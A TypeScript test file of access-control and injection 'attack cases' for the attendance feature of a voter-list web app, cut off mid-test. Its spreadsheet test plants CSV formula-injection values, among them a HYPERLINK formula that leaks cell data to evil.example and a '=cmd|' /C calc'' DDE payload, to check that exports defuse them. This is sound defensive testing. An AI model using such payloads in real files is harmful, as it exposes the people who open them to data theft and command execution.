// A7 attack cases (new tests, no source test). Each one tries to get something the rules refuse, against the real router and the real migrations.
// Duties of the slice, one block each: roles on every route, a member sees only their own rows, a person a newer snapshot left out cannot mark or be marked (also when the file lands
// at the same moment), closed_at in the same update that closes a session, marks append-only, no OR REPLACE / OR IGNORE and no foreign keys off, audit lines without addresses or names,
// an erased list is 410 everywhere, no formula in any exported cell, no mail, one address normal form.
import { describe, expect, test } from "bun:test";
import { readdirSync, readFileSync } from "node:fs";
import { auditAll, verifyAudit } from "../src/audit";
import * as attendance from "../src/attendance";
import { eraseListStatements } from "../src/erase";
import { ERR } from "../src/error-messages";
import { commit, staffActor } from "../src/audit";
import { routeTable } from "../src/router";
import { parseDelimited } from "../src/vendor/csv";
import { entryText } from "./audit-text";
import { enrolVoter, keyOf, makeHarness, moveVoter, newList, removeVoter, setCanAttend, SEED, waiting, type Harness, type Jar } from "./harness";
import { sent } from "./signin-helpers";

const START = Date.UTC(2026, 11, 5, 12, 30); // 2026-12-05T18:00 in India
const NEAR = START - 10 * 60_000;

async function world(extra: Array<[string, string, string]> = []) {
  const h = await makeHarness(); const { jar, sid, slug } = await newList(h);
  const people: Array<[string, string, string]> = [["asha@sample.example", "A-1", "Asha Sample"], ["bharat@sample.example", "B-2", "Bharat Sample"], ...extra];
  for (const [e, u, n] of people) await enrolVoter(h, slug, e, { unit: u, name: n });
  await h.call("POST", `/api/lists/${sid}/records/decide`, { items: await waiting(h, sid, jar), decision: "approve" }, jar);
  await h.call("POST", `/api/lists/${sid}/team`, { email: "co@sample.example" }, jar);
  const coJar = await h.staff("co@sample.example");
  const session = async (mode = "online", title = "Annual meeting") => (await h.call("POST", `/api/lists/${sid}/attendance/sessions`, { title, startsAt: "2026-12-05T18:00", place: "Club house", mode }, jar)).json.session.id as string;
  const fresh = async () => { const a = await h.staff("organizer@sample.example"), b = await h.staff("co@sample.example"); jar.att = a.att; coJar.att = b.att; };
  return { h, jar, coJar, fresh, sid, slug, asha: keyOf(h, sid, { unit: "A-1" }), bharat: keyOf(h, sid, { unit: "B-2" }), session };
}
type W = Awaited<ReturnType<typeof world>>;
const marks = (h: Harness) => (h.raw.query("SELECT COUNT(*) AS n FROM att_marks").get() as { n: number }).n;
const staffRoutes = (w: { sid: string }, aid: string) => [
  { name: "create", method: "POST", path: `/api/lists/${w.sid}/attendance/sessions`, body: { title: "New one", startsAt: "2026-12-06T18:00", mode: "offline" } },
  { name: "list", method: "GET", path: `/api/lists/${w.sid}/attendance/sessions`, body: undefined },
  { name: "open", method: "GET", path: `/api/lists/${w.sid}/attendance/sessions/${aid}`, body: undefined },
  { name: "sheet", method: "GET", path: `/api/lists/${w.sid}/attendance/sessions/${aid}/sheet.csv`, body: undefined },
  { name: "mark", method: "POST", path: `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, body: { voterId: "0".repeat(64) } },
  { name: "close", method: "POST", path: `/api/lists/${w.sid}/attendance/sessions/${aid}/close`, body: {} },
] as const;

// ------------------------------------------------------------------------------------------------------------------ roles
describe("roles: organizer, co-organizer, host seat, member, stranger on every route", () => {
  test("each staff route answers the same refusals as the source for each kind of caller", async () => {
    const w = await world();
    const strangerList = await newList(w.h, { email: "other.organizer@sample.example" });   // a signed-in staff person of ANOTHER list
    await enrolVoter(w.h, strangerList.slug, "z@sample.example", { unit: "Z-1", name: "Zed Other" });
    await w.h.call("POST", `/api/lists/${strangerList.sid}/records/decide`, { items: await waiting(w.h, strangerList.sid, strangerList.jar), decision: "approve" }, strangerList.jar);
    const member = await w.h.member(w.slug, "asha@sample.example");   // a voter of THIS list: cookie attm only
    const memberAsStaff: Jar = { att: member.attm };                   // the member's token offered as a staff cookie
    const removed = await w.h.staff("gone@sample.example");
    await w.h.call("POST", `/api/lists/${w.sid}/team`, { email: "gone@sample.example" }, w.jar);
    await w.h.call("DELETE", `/api/lists/${w.sid}/team/${encodeURIComponent("gone@sample.example")}`, undefined, w.jar);
    // expected status per route: create, list, open, sheet, mark (unknown person: 404 when allowed), close
    const want: Record<string, number[]> = {
      organizer: [201, 200, 200, 200, 404, 200],
      "co-organizer": [403, 200, 200, 200, 404, 403],
      "stranger staff of another list": [404, 404, 404, 404, 404, 404],
      "removed co-organizer": [404, 404, 404, 404, 404, 404],
      "voter (attm cookie only)": [401, 401, 401, 401, 401, 401],
      "voter token sent as the staff cookie": [401, 401, 401, 401, 401, 401],
      "not signed in": [401, 401, 401, 401, 401, 401],
    };
    const who: Record<string, Jar | undefined> = { organizer: w.jar, "co-organizer": w.coJar, "stranger staff of another list": strangerList.jar, "removed co-organizer": removed, "voter (attm cookie only)": member, "voter token sent as the staff cookie": memberAsStaff, "not signed in": undefined };
    for (const [name, expected] of Object.entries(want)) {
      const got: number[] = []; const aid = await w.session("in_person", "For " + name.slice(0, 20));
      for (const r of staffRoutes(w, aid)) got.push((await w.h.call(r.method, r.path, r.body, who[name])).status);
      expect(got, name).toEqual(expected);
    }
    // nothing was written by a refused caller: the seven sessions made for the seven callers and the one the Organizer's create made, no marks
    expect((w.h.raw.query("SELECT COUNT(*) AS n FROM att_sessions").get() as { n: number }).n).toBe(8); expect(marks(w.h)).toBe(0);
  });

  test("the voter routes need the voter's own session for THIS list", async () => {
    const w = await world(); const aid = await w.session("online"); w.h.clock.now = NEAR; await w.fresh();
    const other = await newList(w.h, { email: "organizer3@sample.example" });
    await enrolVoter(w.h, other.slug, "asha@sample.example", { unit: "A-1", name: "Asha Sample" });
    await w.h.call("POST", `/api/lists/${other.sid}/records/decide`, { items: await waiting(w.h, other.sid, other.jar), decision: "approve" }, other.jar);
    const ashaOther = await w.h.member(other.slug, "asha@sample.example"), staffOnly = await w.h.staff("asha@sample.example");
    for (const jar of [undefined, ashaOther, staffOnly, { attm: "f".repeat(64) }] as Array<Jar | undefined>) {
      expect((await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, {}, jar)).status, JSON.stringify(jar)).toBe(401);
      expect((await w.h.call("GET", `/api/v/${w.slug}/attend/me`, undefined, jar)).status).toBe(401);
    }
    expect(marks(w.h)).toBe(0);
    // a list link that is not 16 hex, or unknown, is 404; the staff routes are not reachable with a slug and the voter routes not with an id
    expect((await w.h.call("GET", `/api/v/nothere0000000000/attendance`)).status).toBe(404);
    expect((await w.h.call("GET", `/api/v/${w.sid}/attendance`)).status).toBe(404);
    expect((await w.h.call("GET", `/api/lists/${w.slug}/attendance/sessions`, undefined, w.jar)).status).toBe(404);
  });

  test("the host seat has no role on a list: it gets 404 on every staff route of a list it is not on", async () => {
    const w = await world(); const aid = await w.session("in_person");
    const hostEmail = "host.seat@sample.example"; w.h.env.PERMANENT_HOST_EMAIL = hostEmail;
    const jar = await w.h.staff(hostEmail);
    for (const r of staffRoutes(w, aid)) expect((await w.h.call(r.method, r.path, r.body, jar)).status, r.name).toBe(404);
  });

  test("the harness stands in for the Voter List only in the test: the router has no such route", async () => {
    expect(routeTable().some((r) => /records|decide/.test(String(r.re)))).toBe(false);
  });

  test("a write without the page header or from another site is refused before anything is read", async () => {
    const w = await world(); const aid = await w.session("in_person");
    const bare = await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.asha }, w.jar, { "x-att": "0" });
    const foreign = await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.asha }, w.jar, { origin: "http://evil.example" });
    expect([bare.status, foreign.status]).toEqual([403, 403]); expect(marks(w.h)).toBe(0);
  });
});

// ------------------------------------------------------------------------------------------------------------------ a member sees only their own rows
describe("a member sees only their own rows", () => {
  test("attend/me holds the voter's own flats only; the public pages hold no one else; another person's key does not mark them", async () => {
    const w = await world([["asha@sample.example", "A-9", "Asha Second"]]); const aid = await w.session("online"); w.h.clock.now = NEAR;
    const v = await w.h.member(w.slug, "asha@sample.example");
    const me = await w.h.call("GET", `/api/v/${w.slug}/attend/me`, undefined, v);
    expect(me.json.rows.map((r: { unit: string }) => r.unit).sort()).toEqual(["A-1", "A-9"]);
    for (const other of ["bharat", "B-2", "Bharat", "Sample Heights"]) if (other !== "Sample Heights") expect(me.text).not.toContain(other);
    expect(me.text).not.toContain(w.bharat);
    for (const u of [`/api/v/${w.slug}/attendance`, `/api/v/${w.slug}/attendance/${aid}`]) for (const bad of ["bharat", "Bharat", "B-2", w.bharat, "asha@", "A-9"]) expect((await w.h.call("GET", u, undefined, v)).text, u).not.toContain(bad);
    // she names Bharat's key: the answer is "say which one" and nothing is marked
    const r = await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, { voterId: w.bharat }, v);
    expect(r.status).toBe(400); expect(r.json.code).toBe("which_one"); expect(marks(w.h)).toBe(0);
    // and a key that is not a key at all
    for (const junk of ["nobody", "x".repeat(500), 5, null, { a: 1 }]) { const j = await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, { voterId: junk }, v); expect([400, 403]).toContain(j.status); }
    expect(marks(w.h)).toBe(0);
  });

  test("a voter of the list cannot reach the team's pages with their voter session", async () => {
    const w = await world(); const aid = await w.session("online");
    const v = await w.h.member(w.slug, "asha@sample.example");
    for (const r of staffRoutes(w, aid)) expect((await w.h.call(r.method, r.path, r.body, v)).status, r.name).toBe(401);
  });
});

// ------------------------------------------------------------------------------------------------------------------ a person a newer snapshot left out
describe("a person removed by a newer snapshot cannot mark or be marked", () => {
  test("in a session that is still open: no self-mark, no team mark, nothing written; the mark they made earlier stays", async () => {
    const w = await world(); const aid = await w.session("online"); w.h.clock.now = NEAR; await w.fresh();
    const asha = await w.h.member(w.slug, "asha@sample.example");
    await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.bharat }, w.jar);   // Bharat marked before he is removed
    const gone = await removeVoter(w.h, w.sid, w.asha);   // the next snapshot does not hold Asha
    expect(gone.emailId).toBe("asha@sample.example");
    expect((await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, {}, asha)).status).toBe(401);   // her voter session no longer works (A6)
    expect((await w.h.call("GET", `/api/v/${w.slug}/attend/me`, undefined, asha)).status).toBe(401);
    const team = await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.asha }, w.jar);
    expect(team.status).toBe(404); expect(team.json.code).toBe("not_on_list");
    expect(marks(w.h)).toBe(1);
    await removeVoter(w.h, w.sid, w.bharat);   // now Bharat is removed too: his mark stays, and still shows
    const open = await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}`, undefined, w.jar);
    expect(open.json.people.map((p: any) => [p.unit, p.present])).toEqual([["B-2", true]]);
    expect(open.json.session.counts).toEqual({ eligible: 1, present: 1 });
  });

  test("a person who may no longer attend (a newer snapshot says so) cannot be marked", async () => {
    const w = await world(); const aid = await w.session("in_person");
    await setCanAttend(w.h, w.sid, w.bharat, false);
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.bharat }, w.coJar)).json.code).toBe("not_on_list");
    expect(marks(w.h)).toBe(0);
  });

  test("a person who moved flat is a new person: the old key cannot be marked in an open session, the new one is not in the old session, and a new session has the new one", async () => {
    const w = await world(); const aid = await w.session("in_person");
    const moved = await moveVoter(w.h, w.sid, w.asha, "A-77");
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.asha }, w.jar)).status).toBe(404);
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: moved }, w.jar)).status).toBe(404);   // not on the snapshot this session runs on (a session keeps its list)
    const fresh = await w.session("in_person", "Second meeting");
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${fresh}/mark`, { voterId: moved }, w.jar)).status).toBe(200);
    expect(marks(w.h)).toBe(1);
  });

  test("a person added by a newer snapshot is not in an older session, and not counted there", async () => {
    const w = await world(); const aid = await w.session("in_person");
    await enrolVoter(w.h, w.slug, "chitra@sample.example", { unit: "C-3", name: "Chitra Sample" });
    await w.h.call("POST", `/api/lists/${w.sid}/records/decide`, { items: await waiting(w.h, w.sid, w.jar), decision: "approve" }, w.jar);
    const c3 = keyOf(w.h, w.sid, { unit: "C-3" });
    expect((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}`, undefined, w.jar)).json.session.counts.eligible).toBe(2);
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: c3 }, w.jar)).status).toBe(404);
    expect((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${await w.session("in_person", "Later")}`, undefined, w.jar)).json.session.counts.eligible).toBe(3);
  });

  test("a closed session keeps its people when a newer snapshot leaves someone out; an open one does not", async () => {
    const w = await world(); const open = await w.session("in_person", "Open one"), closed = await w.session("in_person", "Closed one");
    await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${closed}/close`, {}, w.jar);
    await removeVoter(w.h, w.sid, w.bharat);
    const counts = async (id: string) => (await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${id}`, undefined, w.jar)).json.session.counts;
    expect(await counts(closed)).toEqual({ eligible: 2, present: 0 }); expect(await counts(open)).toEqual({ eligible: 1, present: 0 });
    expect((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${closed}/sheet.csv`, undefined, w.jar)).text).toContain("Bharat Sample");
  });

  test("a newer snapshot that lands at the same moment as the mark still wins: nothing is written", async () => {
    const w = await world(); const aid = await w.session("in_person"); let done = false;
    const list = (await attendance.getList(w.h.env, w.sid))!;
    const ctx = { env: { ...w.h.env, DB: { prepare: (s: string) => w.h.env.DB.prepare(s), batch: async (st: any[]) => { if (!done) { done = true; await removeVoter(w.h, w.sid, w.asha); } return w.h.env.DB.batch(st); } } }, now: w.h.clock.now, email: "organizer@sample.example", role: "organizer" as const, list };
    await expect(attendance.markByTeam(ctx as any, aid, w.asha)).rejects.toMatchObject({ status: 409, message: ERR.personNotOnList });
    expect(marks(w.h)).toBe(0);
  });

  test("a close that lands at the same moment as the mark still wins: nothing is written", async () => {
    const w = await world(); const aid = await w.session("in_person"); let done = false;
    const list = (await attendance.getList(w.h.env, w.sid))!;
    const ctx = { env: { ...w.h.env, DB: { prepare: (s: string) => w.h.env.DB.prepare(s), batch: async (st: any[]) => { if (!done) { done = true; await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/close`, {}, w.jar); } return w.h.env.DB.batch(st); } } }, now: w.h.clock.now, email: "organizer@sample.example", role: "organizer" as const, list };
    await expect(attendance.markByTeam(ctx as any, aid, w.asha)).rejects.toMatchObject({ status: 409, message: ERR.closedMeanwhile });
    expect(marks(w.h)).toBe(0);
  });
});

// ------------------------------------------------------------------------------------------------------------------ closed_at, append-only, no OR REPLACE, foreign keys
describe("closing, append-only marks and the rules of the schema", () => {
  test("closed_at is set by the SAME update that closes the session, and the close is one batch with its audit line", async () => {
    const w = await world(); const aid = await w.session("in_person"); const seen: string[] = []; let batches = 0;
    const list = (await attendance.getList(w.h.env, w.sid))!;
    const spy = { ...w.h.env, DB: { prepare: (s: string) => { seen.push(s); return w.h.env.DB.prepare(s); }, batch: (st: any[]) => { batches++; return w.h.env.DB.batch(st); } } };
    const r = await attendance.closeSession({ env: spy as any, now: w.h.clock.now, email: "organizer@sample.example", role: "organizer", list }, aid);
    const upd = seen.filter((s) => /^UPDATE att_sessions/i.test(s));
    expect(upd).toHaveLength(1); expect(upd[0]).toMatch(/status = 'closed'/); expect(upd[0]).toMatch(/closed_at = \?/);
    expect(batches).toBe(1);
    expect(r.session.closedAt).toBe(w.h.clock.now);
    expect(w.h.raw.query("SELECT status, closed_at FROM att_sessions WHERE id = ?").get(aid)).toEqual({ status: "closed", closed_at: w.h.clock.now });
    // a second close, and any later edit of the row, are refused by the schema too
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/close`, {}, w.jar)).status).toBe(409);
    expect(() => w.h.raw.query("UPDATE att_sessions SET status = 'open'").run()).toThrow();
    expect(() => w.h.raw.query("UPDATE att_sessions SET closed_at = 1 WHERE id = ?").run(aid)).toThrow();
  });

  test("marks are append-only whatever the caller does: no update, no delete, no replace, no second mark", async () => {
    const w = await world(); const aid = await w.session("in_person");
    await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: w.asha }, w.jar);
    const row = w.h.raw.query("SELECT * FROM att_marks").get() as Record<string, any>;
    for (const sql of ["UPDATE att_marks SET method = 'organizer'", "UPDATE OR REPLACE att_marks SET marked_by = 'p_x'", "DELETE FROM att_marks"]) expect(() => w.h.raw.query(sql).run(), sql).toThrow();
    expect(() => w.h.raw.query("INSERT OR REPLACE INTO att_marks (session_id, list_id, snapshot_id, person_key, method, marked_by, marked_at, unit_at_mark) VALUES (?, ?, ?, ?, 'organizer', 'p_y', 9, ?)").run(row.session_id, row.list_id, row.snapshot_id, row.person_key, row.unit_at_mark)).toThrow();
    expect(() => w.h.raw.query("INSERT OR IGNORE INTO att_marks (session_id, list_id, snapshot_id, person_key, method, marked_by, marked_at, unit_at_mark) VALUES (?, ?, ?, ?, 'organizer', 'p_y', 9, ?)").run(row.session_id, row.list_id, row.snapshot_id, row.person_key, row.unit_at_mark)).toThrow();
    expect(w.h.raw.query("SELECT * FROM att_marks").all()).toEqual([row]);
    // the mark names the person of the snapshot the session runs on, not one of another snapshot or list
    expect(() => w.h.raw.query("INSERT INTO att_marks (session_id, list_id, snapshot_id, person_key, method, marked_by, marked_at, unit_at_mark) VALUES (?, ?, ?, ?, 'organizer', 'p_z', 9, 'A-1')").run(row.session_id, row.list_id, row.snapshot_id, "e".repeat(64))).toThrow();
  });

  test("the code never uses OR REPLACE, OR IGNORE or ON CONFLICT on a guarded table, never switches foreign keys off, and uses one address normal form", () => {
    const own = ["src/attendance.ts", "src/router.ts", "src/intake.ts", "src/team.ts", "src/erase.ts", "src/error-messages.ts"];
    for (const f of own) {
      const src = readFileSync(f, "utf8").replace(/\/\/.*$/gm, "");
      expect(src, f).not.toMatch(/INSERT\s+OR\s+(REPLACE|IGNORE)|UPDATE\s+OR\s+(REPLACE|IGNORE)|REPLACE\s+INTO/i);
      expect(src, f).not.toMatch(/foreign_keys\s*=?\s*(OFF|0|false)/i);
    }
    const att = readFileSync("src/attendance.ts", "utf8");
    expect(att).not.toMatch(/\.toLowerCase\(\)\s*(===|!==|==)/);   // no ad-hoc address comparison: every address goes through addressOf
    expect(att).toContain('from "./person"');
    // no source file of this slice turns foreign keys off anywhere else either
    for (const f of readdirSync("src").filter((x) => x.endsWith(".ts"))) expect(readFileSync("src/" + f, "utf8"), f).not.toMatch(/PRAGMA\s+foreign_keys\s*=\s*(OFF|0)/i);
  });
});

// ------------------------------------------------------------------------------------------------------------------ audit lines, mail, formulas, erase
describe("audit lines, mail, spreadsheet cells and the erased list", () => {
  test("no audit line of the slice holds an address, a name, a phone number or a flat; the chain verifies", async () => {
    const w = await world([["family@sample.example", "C-3", "Chitra Family"]]); const aid = await w.session("online");
    w.h.clock.now = NEAR; await w.fresh();
    const v = await w.h.member(w.slug, "asha@sample.example");
    await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, {}, v);
    await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: keyOf(w.h, w.sid, { unit: "C-3" }) }, w.coJar);
    await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}/sheet.csv`, undefined, w.jar);
    await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/close`, {}, w.jar);
    const entries = await auditAll(w.h.env, w.sid); const text = entryText(entries);   // the entry content only: hash and signature are random text, and a flat like B-2 can appear in it by chance
    const types = entries.map((e) => e.entry.type);
    for (const t of ["attendance.session_created", "attendance.marked", "attendance.sheet_exported", "attendance.session_closed"]) expect(types, t).toContain(t);
    for (const bad of ["@", "sample.example", "Asha", "Bharat", "Chitra", "Family", "A-1", "B-2", "C-3", "9000000", "Annual meeting", "Club house", "Seed"]) expect(text, bad).not.toContain(bad);
    expect(w.h.raw.query("SELECT COUNT(*) AS n FROM audit_entries WHERE entry_json LIKE '%@%' OR type LIKE '%@%'").get()).toEqual({ n: 0 });
    expect((await verifyAudit(w.h.env, w.sid)).ok).toBe(true);
    // a mark's line names the marker and the person only by private codes
    const m = entries.filter((e) => e.entry.type === "attendance.marked").map((e) => e.entry.payload as Record<string, string>);
    for (const p of m) expect(p.voter).toMatch(/^p_[0-9a-f]{12}$/);
    for (const e of entries.filter((x) => x.entry.type === "attendance.marked")) expect((e.entry.actor as { pid: string }).pid).toMatch(/^p_[0-9a-f]{12}$/);
  });

  test("the audit search reads the entry content only: a flat that appears in a hash or signature by chance is not found, and a flat in the content is", () => {
    const line = (content: object, sig: string) => ({ entry: content, hash: "0".repeat(64), sig }) as never;
    expect(entryText([line({ type: "t", payload: {} }, "xxB-2xxA-1xxAshaxx")])).not.toMatch(/B-2|A-1|Asha/);
    expect(entryText([line({ type: "t", payload: { flat: "B-2" } }, "x")])).toContain("B-2");
    // and every audit search of the suite goes through it: no test stringifies a whole signed line
    for (const f of readdirSync("test").filter((n) => /\.test\.ts$/.test(n))) expect(readFileSync("test/" + f, "utf8"), f).not.toMatch(/JSON\.stringify\(\s*(entries|await auditAll)/);
  });

  test("none of the attendance routes sends or queues a mail", async () => {
    const w = await world(); const aid = await w.session("online"); w.h.clock.now = NEAR; await w.fresh();
    const v = await w.h.member(w.slug, "asha@sample.example");   // sign-in mails are queued here, before the count
    const outbox = () => (w.h.raw.query("SELECT COUNT(*) AS n FROM mail_outbox").get() as { n: number }).n, before = outbox(), sentBefore = sent.length, hits = () => (w.h.raw.query("SELECT COUNT(*) AS n FROM rate_hits WHERE k LIKE 'mail-place:%'").get() as { n: number }).n, placeBefore = hits();
    for (const r of staffRoutes(w, aid)) await w.h.call(r.method, r.path, r.body, w.jar);
    await w.h.call("POST", `/api/v/${w.slug}/attendance/${aid}/here`, {}, v);
    for (const u of [`/api/v/${w.slug}/attendance`, `/api/v/${w.slug}/attendance/${aid}`, `/api/v/${w.slug}/attend/me`]) await w.h.call("GET", u, undefined, v);
    expect(outbox()).toBe(before); expect(sent.length).toBe(sentBefore); expect(hits()).toBe(placeBefore);
    expect(readFileSync("src/attendance.ts", "utf8")).not.toMatch(/sendMail|from "\.\/mail"|fetch\(/);
  });

  test("no cell of the sheet can start a formula: equals, plus, minus, at, tab, carriage return, after white space or an invisible character, in the full and the limited view", async () => {
    const ZW = String.fromCharCode(0x200b), BOM = String.fromCharCode(0xfeff), SHY = String.fromCharCode(0xad);
    const hostile: Array<[string, string, string]> = [
      ["plus.one@sample.example", "=1+1", '=HYPERLINK("http://evil.example/?x="&A1,"click")'], ["minus.two@sample.example", "-2", "-2+3"], ["at.three@sample.example", "@SUM(1)", "@SUM(1+1)"],
      ["+lead@sample.example", "+7", "+1+1"], ["-lead@sample.example", "9", ZW + "=1+1"], ["bom@sample.example", "8", BOM + "+cmd"], ["shy@sample.example", "7", SHY + "@x"],
    ];
    const w = await world(hostile); const aid = await w.session("in_person");
    // mark them all, so the "Marked at" and "Marked how" cells are written too
    for (const [e, u] of hostile) expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: keyOf(w.h, w.sid, { unit: u, email: e }) }, w.jar)).status).toBe(200);
    const CELL = new RegExp("^[\\s\\x00-\\x1f\\x7f-\\x9f" + SHY + ZW + BOM + String.fromCharCode(0x200c, 0x200d, 0x200e, 0x200f, 0x2060) + "]*[=+\\-@]");
    for (const [name, jar] of [["full", w.jar], ["limited", w.coJar]] as const) {
      const text = (await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}/sheet.csv`, undefined, jar)).text;
      const cells = parseDelimited(text, ",").flat();
      expect(cells.length).toBeGreaterThan(8 * 6);
      for (const c of cells) expect(CELL.test(c), `${name}: ${JSON.stringify(c)}`).toBe(false);
    }
    // the data is still there, only written as text: the Organizer's sheet holds each hostile value after a leading apostrophe
    const full = parseDelimited((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}/sheet.csv`, undefined, w.jar)).text, ",").flat();
    for (const want of ["'=1+1", "'-2", "'@SUM(1)", "'+7", "'-lead@sample.example", "'+lead@sample.example"]) expect(full, want).toContain(want);
    expect(full.some((c) => c.includes('HYPERLINK("http://evil.example'))).toBe(true);
    // The intake (squeeze) strips most invisible characters from names and flats, so a file cannot bring one. The sheet must not rely on that: a row written straight into the newest
    // snapshot (a later slice, a bug, a hand edit) is defused too, in both views. The session is made after the row, on the snapshot that holds it.
    const snapId = (w.h.raw.query("SELECT id FROM att_snapshots WHERE list_id = ? ORDER BY seq DESC LIMIT 1").get(w.sid) as { id: string }).id;
    w.h.raw.query("INSERT INTO att_people (list_id, snapshot_id, person_key, source, unit, unit_key, email_id, name, capacity, mobile, can_attend) VALUES (?, ?, ?, 'snapshot', ?, 'RAW1', 'raw.row@sample.example', ?, 'Owner', '', 1)").run(w.sid, snapId, "c".repeat(64), ZW + "+9", BOM + "=cmd|' /C calc'!A0");
    const aid3 = await w.session("in_person", "Third meeting");
    for (const [name, jar] of [["full", w.jar], ["limited", w.coJar]] as const) {
      const cells = parseDelimited((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid3}/sheet.csv`, undefined, jar)).text, ",").flat();
      expect(cells.some((c) => c.includes("+9")), name).toBe(true);   // the raw row is in the sheet
      for (const c of cells) expect(CELL.test(c), `${name}: ${JSON.stringify(c)}`).toBe(false);
    }
    expect(attendance.safeCell(ZW + "=1")).toBe("'" + ZW + "=1"); expect(attendance.safeCell(BOM + "+1")).toBe("'" + BOM + "+1"); expect(attendance.safeCell(" \t-1")).toBe("' \t-1"); expect(attendance.safeCell(SHY + "@a")).toBe("'" + SHY + "@a");
    // the helper itself
    expect(attendance.safeCell("=1")).toBe("'=1"); expect(attendance.safeCell("\t=1")).toBe("'\t=1"); expect(attendance.safeCell("A=1")).toBe("A=1"); expect(attendance.safeCell(5)).toBe("5"); expect(attendance.safeCell(null)).toBe("");
  });

  test("an erased list is 410 on every attendance route, for every caller, and writes nothing", async () => {
    const w = await world(); const aid = await w.session("online"); w.h.clock.now = NEAR; await w.fresh();
    const v = await w.h.member(w.slug, "asha@sample.example");
    const own = await newList(w.h, { email: "organizer@sample.example" });   // the Organizer works on a second list, so their staff session survives the erase of the first
    expect(own.sid).not.toBe(w.sid);
    const stranger = await newList(w.h, { email: "someone.else@sample.example" });
    await commit(w.h.env, w.sid, eraseListStatements(w.h.env, w.sid, w.h.clock.now), "attendance.list_erased", await staffActor(w.h.env, "organizer@sample.example", "organizer"), { people: 3 }, w.h.clock.now);
    const staff = staffRoutes(w, aid);
    for (const [who, jar] of [["organizer", w.jar], ["stranger staff", stranger.jar]] as const) for (const r of staff) { const x = await w.h.call(r.method, r.path, r.body, jar); expect([who, r.name, x.status, x.json?.code]).toEqual([who, r.name, 410, "erased"]); }
    for (const [m, p, b] of [["GET", `/api/v/${w.slug}/attendance`], ["GET", `/api/v/${w.slug}/attendance/${aid}`], ["GET", `/api/v/${w.slug}/attend/me`], ["POST", `/api/v/${w.slug}/attendance/${aid}/here`, {}]] as const) {
      for (const jar of [undefined, v]) { const x = await w.h.call(m, p, b, jar); expect([m, p, x.status, x.json?.code]).toEqual([m, p, 410, "erased"]); }
    }
    expect(marks(w.h)).toBe(0); expect(w.h.raw.query("SELECT COUNT(*) AS n FROM att_sessions").get()).toEqual({ n: 0 });
    // the functions refuse too, whatever route called them
    const dead = (await attendance.getList(w.h.env, w.sid))!;
    await expect(attendance.myRows(w.h.env, dead, "asha@sample.example")).rejects.toMatchObject({ status: 410 });
    await expect(attendance.markSelf(w.h.env, NEAR, dead, "asha@sample.example", aid)).rejects.toMatchObject({ status: 410 });
    await expect(attendance.publicSessions(w.h.env, dead)).rejects.toMatchObject({ status: 410 });
  });

  test("a session cannot be made on a list with no snapshot, and a session of one list is not reachable through another list", async () => {
    const w = await world(); const aid = await w.session("in_person");
    const b = await newList(w.h, { email: "organizer@sample.example" });
    await enrolVoter(w.h, b.slug, "q@sample.example", { unit: "Q-1", name: "Quill Other" });
    await w.h.call("POST", `/api/lists/${b.sid}/records/decide`, { items: await waiting(w.h, b.sid, b.jar), decision: "approve" }, b.jar);
    // list A's session through list B's path (the same Organizer is on both), and list B's person on list A's session
    for (const r of [["GET", `/api/lists/${b.sid}/attendance/sessions/${aid}`], ["GET", `/api/lists/${b.sid}/attendance/sessions/${aid}/sheet.csv`]] as const) expect((await w.h.call(r[0], r[1], undefined, w.jar)).status).toBe(404);
    expect((await w.h.call("POST", `/api/lists/${b.sid}/attendance/sessions/${aid}/mark`, { voterId: keyOf(w.h, b.sid, { unit: "Q-1" }) }, w.jar)).status).toBe(404);
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: keyOf(w.h, b.sid, { unit: "Q-1" }) }, w.jar)).json.code).toBe("not_on_list");
    expect((await w.h.call("POST", `/api/lists/${b.sid}/attendance/sessions/${aid}/close`, {}, w.jar)).status).toBe(404);
    expect(marks(w.h)).toBe(0);
    // no snapshot (cannot happen through the routes: the import makes both): the plain 409
    w.h.raw.query("INSERT INTO att_lists (id, name, country, tz_offset_min, source, source_list_id, verify_slug, created_by, created_at) VALUES ('lst_bare', 'Bare list', 'India', 330, 'snapshot', 'vl-bare', 'abcdef0123456789', 'p_x', 1)").run();
    w.h.raw.query("INSERT INTO memberships (list_id, email, role, status, invited_by, created_at) VALUES ('lst_bare', 'organizer@sample.example', 'organizer', 'active', 'p_x', 1)").run();
